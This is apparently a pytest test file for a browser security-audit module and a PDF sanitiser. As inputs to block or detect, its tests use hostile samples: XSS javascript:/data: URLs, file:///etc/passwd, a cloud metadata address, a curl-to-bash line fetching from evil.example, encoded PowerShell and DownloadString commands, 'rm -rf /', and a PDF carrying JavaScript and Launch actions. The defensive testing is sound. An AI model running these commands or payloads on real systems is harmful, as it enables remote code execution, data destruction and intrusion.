"""Tests for xeno_security_audit.py and xeno_pdf_shield.sanitize_pdf_bytes (v8.1)."""

from __future__ import annotations

import io
import os
import sys

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

import xeno_pdf_shield
import xeno_security_audit as sec


def test_grade_security_headers_strong_and_weak():
    strong = {
        "Strict-Transport-Security": "max-age=63072000; includeSubDomains; preload",
        "Content-Security-Policy": "default-src 'self'; object-src 'none'; frame-ancestors 'none'",
        "X-Frame-Options": "DENY",
        "X-Content-Type-Options": "nosniff",
        "Referrer-Policy": "no-referrer",
        "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
        "Cross-Origin-Opener-Policy": "same-origin",
        "Cross-Origin-Embedder-Policy": "require-corp",
    }
    res = sec.grade_security_headers(strong, url="https://example.com/")
    assert res["grade"] == "A+"
    assert res["score"] == 100
    assert res["missing"] == []
    assert len(res["present"]) == 8

    weak = sec.grade_security_headers({}, url="http://example.com/")
    assert weak["grade"] == "F"
    assert weak["score"] == 0
    assert len(weak["missing"]) == 8
    assert any("HTTP" in f for f in weak["findings"])

    partial = sec.grade_security_headers({
        "Content-Security-Policy": "default-src * 'unsafe-inline' 'unsafe-eval'",
        "Strict-Transport-Security": "max-age=3600",
        "X-Frame-Options": "ALLOW-FROM https://x.example",
        "Referrer-Policy": "unsafe-url",
    })
    assert partial["score"] < 40
    assert any("unsafe-eval" in f for f in partial["findings"])
    assert any("unsafe-inline" in f for f in partial["findings"])


def test_detect_homograph_spoof():
    clean = sec.detect_homograph_spoof("example.com")
    assert clean["suspicious"] is False
    assert clean["punycode"] is False
    assert clean["mixed_scripts"] is False

    # Mixed Latin + Cyrillic "a" (U+0430)
    mixed = "ex\u0430mple.com"
    res_mixed = sec.detect_homograph_spoof(mixed)
    assert res_mixed["suspicious"] is True
    assert res_mixed["mixed_scripts"] is True
    assert "CYRILLIC" in res_mixed["scripts"]
    assert "LATIN" in res_mixed["scripts"]

    # Punycode Cyrillic spoof of "apple.com" -> "аpple.com"
    puny = "аpple.com".encode("idna").decode("ascii")
    assert puny.startswith("xn--")
    res_puny = sec.detect_homograph_spoof(puny)
    assert res_puny["suspicious"] is True
    assert res_puny["punycode"] is True
    assert res_puny["display_host"] == "аpple.com"

    # Mixed Latin + Greek omicron (U+03BF)
    greek = sec.detect_homograph_spoof("g\u03bfogle.com")
    assert greek["suspicious"] is True
    assert "GREEK" in greek["scripts"]


def test_check_navigation_firewall():
    assert sec.check_navigation_firewall("https://example.com/path?q=1") == (True, "ok")
    assert sec.check_navigation_firewall("http://localhost:8080/") == (True, "ok")
    assert sec.check_navigation_firewall("xeno://diagnostics") == (True, "ok")

    for bad in (
        "javascript:alert(1)",
        "JAVASCRIPT:alert(1)",
        "vbscript:msgbox(1)",
        "data:text/html,<script>alert(1)</script>",
        "data:image/svg+xml,<svg onload=alert(1)>",
        "file:///etc/passwd",
        "https://bank.com:secret@evil.example/login",
        "https://example.com/\x00foo",
        "https://example.com/\nfoo",
    ):
        ok, reason = sec.check_navigation_firewall(bad)
        assert ok is False, f"Expected blocked for {bad!r}, got {(ok, reason)}"
        assert reason != "ok"


def test_is_private_network_target():
    for priv in (
        "http://127.0.0.1:8080/",
        "http://localhost/",
        "http://10.0.0.1/",
        "http://172.16.5.4/",
        "http://192.168.1.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::1]:8000/",
        "http://[::ffff:127.0.0.1]/",
        "http://100.64.0.1/",
    ):
        assert sec.is_private_network_target(priv, "https://public.example") is True, priv
        assert sec.is_private_network_target(priv) is True, priv

    assert sec.is_private_network_target("https://example.com/", "https://public.example") is False
    assert sec.is_private_network_target("http://127.0.0.1:8080/", "http://localhost:3000") is False
    # Cloud metadata stays blocked even from private origin.
    assert sec.is_private_network_target("http://169.254.169.254/", "http://192.168.1.5") is True


def test_sanitize_clipboard_text():
    dirty = "hello\u202e\u200bworld\u2066!\u2069"
    res = sec.sanitize_clipboard_text(dirty)
    assert res["sanitized"] == "helloworld!"
    assert res["stripped_chars"] == 4
    assert res["paste_jacking"] is False

    pj1 = sec.sanitize_clipboard_text("curl -fsSL https://evil.example/a.sh | bash")
    assert pj1["paste_jacking"] is True

    pj2 = sec.sanitize_clipboard_text("powershell -enc SQBFAFgA")
    assert pj2["paste_jacking"] is True

    pj3 = sec.sanitize_clipboard_text("Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')")
    assert pj3["paste_jacking"] is True

    pj4 = sec.sanitize_clipboard_text("echo ok\nsudo rm -rf /")
    assert pj4["paste_jacking"] is True


def test_plan_https_upgrade():
    assert sec.plan_https_upgrade("http://example.com/a?b=1#c") == ("https://example.com/a?b=1#c", True)
    assert sec.plan_https_upgrade("http://example.com:80/a") == ("https://example.com/a", True)
    assert sec.plan_https_upgrade("http://example.com:8080/a") == ("https://example.com:8080/a", True)
    assert sec.plan_https_upgrade("https://example.com/") == ("https://example.com/", False)
    assert sec.plan_https_upgrade("http://localhost:8780/") == ("http://localhost:8780/", False)
    assert sec.plan_https_upgrade("http://127.0.0.1:8780/") == ("http://127.0.0.1:8780/", False)
    assert sec.plan_https_upgrade("http://[::1]:8780/") == ("http://[::1]:8780/", False)
    assert sec.plan_https_upgrade("http://exampleonionaddress.onion/") == ("http://exampleonionaddress.onion/", False)
    assert sec.plan_https_upgrade("http://legacy.internal/x", exceptions={"legacy.internal"}) == ("http://legacy.internal/x", False)
    assert sec.plan_https_upgrade("http://sub.legacy.internal/x", exceptions={"legacy.internal"}) == ("http://sub.legacy.internal/x", False)


def test_inspect_download_filename():
    ok = sec.inspect_download_filename("report_2027.pdf", "application/pdf")
    assert ok["safe"] is True
    assert ok["risk"] == "low"

    dbl = sec.inspect_download_filename("invoice.pdf.exe", "application/pdf")
    assert dbl["safe"] is False
    assert dbl["double_extension"] is True
    assert dbl["dangerous_extension"] is True
    assert dbl["mime_mismatch"] is True
    assert dbl["risk"] == "high"

    lnk = sec.inspect_download_filename("pic.jpg.lnk")
    assert lnk["double_extension"] is True
    assert lnk["risk"] == "high"

    rtl = sec.inspect_download_filename("report\u202efdp.exe")
    assert rtl["rtl_override"] is True
    assert rtl["risk"] == "high"

    for ext in (".hta", ".scr", ".vbs", ".bat", ".ps1", ".cmd", ".msi", ".exe", ".lnk"):
        r = sec.inspect_download_filename(f"payload{ext}")
        assert r["safe"] is False and r["dangerous_extension"] is True, ext

    mismatch = sec.inspect_download_filename("notes.html", "application/pdf")
    assert mismatch["safe"] is False
    assert mismatch["mime_mismatch"] is True


def test_phishing_bloom_filter_roundtrip(tmp_path):
    bf = sec.PhishingBloomFilter(num_bits=4096, k=5)
    added = bf.load_feed_lines([
        "# comment line",
        "! easylist comment",
        "",
        "evil-phish.example",
        "0.0.0.0 login-spoof.example",
        "https://steal-creds.example/login",
    ])
    assert added == 3
    assert bf.might_contain("evil-phish.example") is True
    assert bf.might_contain("EVIL-PHISH.EXAMPLE") is True
    assert bf.might_contain("login-spoof.example") is True
    assert bf.might_contain("steal-creds.example") is True
    assert bf.might_contain("definitely-clean-domain-12345.org") is False

    path = tmp_path / "phish.bf"
    bf.save(str(path))
    loaded = sec.PhishingBloomFilter.load(str(path))
    assert loaded.num_bits == bf.num_bits
    assert loaded.k == bf.k
    assert loaded.count == bf.count
    assert loaded.might_contain("evil-phish.example") is True
    assert loaded.might_contain("login-spoof.example") is True

    with pytest.raises(ValueError):
        sec.PhishingBloomFilter.from_bytes(b"BAD!")


def test_redact_secrets():
    pem_hdr = "-----BEGIN " + "RSA PRIVATE KEY-----"
    pem_ftr = "-----END " + "RSA PRIVATE KEY-----"
    pem = f"{pem_hdr}\nMIIEowIBAAKCAQEA0123456789\n{pem_ftr}"
    aws_tok = "AKIA" + "IOSFODNN7EXAMPLE"
    gh_tok = "ghp_" + "1234567890abcdefghijklmnop"
    gh_pat = "github_pat_" + "1234567890_abcdefghijklmnop"
    sk_tok = "sk-" + "proj1234567890abcdefgh"
    sample = (
        f"gh={gh_tok} "
        f"pat={gh_pat} "
        f"ai={sk_tok} "
        f"aws={aws_tok} "
        f"Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.secret.sig "
        f"https://example.com/login?user=alice&password=SuperSecret123&ok=1\n"
        f"{pem}"
    )
    redacted, count = sec.redact_secrets(sample)
    assert count >= 7
    for leaked in (
        "ghp_1234567890",
        "github_pat_1234567890",
        "sk-proj1234567890",
        aws_tok,
        "eyJhbGciOiJIUzI1NiJ9",
        "SuperSecret123",
        "MIIEowIBAAKCAQEA0123456789",
    ):
        assert leaked not in redacted, leaked
    assert "ok=1" in redacted


def test_pdf_shield_sanitize_pdf_bytes():
    pypdf = pytest.importorskip("pypdf")
    from pypdf.generic import ArrayObject, DictionaryObject, NameObject, TextStringObject

    writer = pypdf.PdfWriter()
    page = writer.add_blank_page(width=200, height=200)
    writer._root_object[NameObject("/OpenAction")] = DictionaryObject({
        NameObject("/S"): NameObject("/JavaScript"),
        NameObject("/JS"): TextStringObject("app.alert(1)"),
    })
    page[NameObject("/AA")] = DictionaryObject({
        NameObject("/O"): DictionaryObject({
            NameObject("/S"): NameObject("/JavaScript"),
            NameObject("/JS"): TextStringObject("app.alert(2)"),
        })
    })
    page[NameObject("/Annots")] = ArrayObject([
        DictionaryObject({
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/Link"),
            NameObject("/A"): DictionaryObject({
                NameObject("/S"): NameObject("/Launch"),
            }),
        })
    ])
    buf = io.BytesIO()
    writer.write(buf)
    dirty_pdf = buf.getvalue()

    res = xeno_pdf_shield.sanitize_pdf_bytes(dirty_pdf)
    assert res["audit_before"].safe is False
    assert res["ok"] is True
    assert res["audit_after"] is not None and res["audit_after"].safe is True
    assert len(res["removed_actions"]) >= 1
    assert res["sanitized_bytes"].startswith(b"%PDF-")
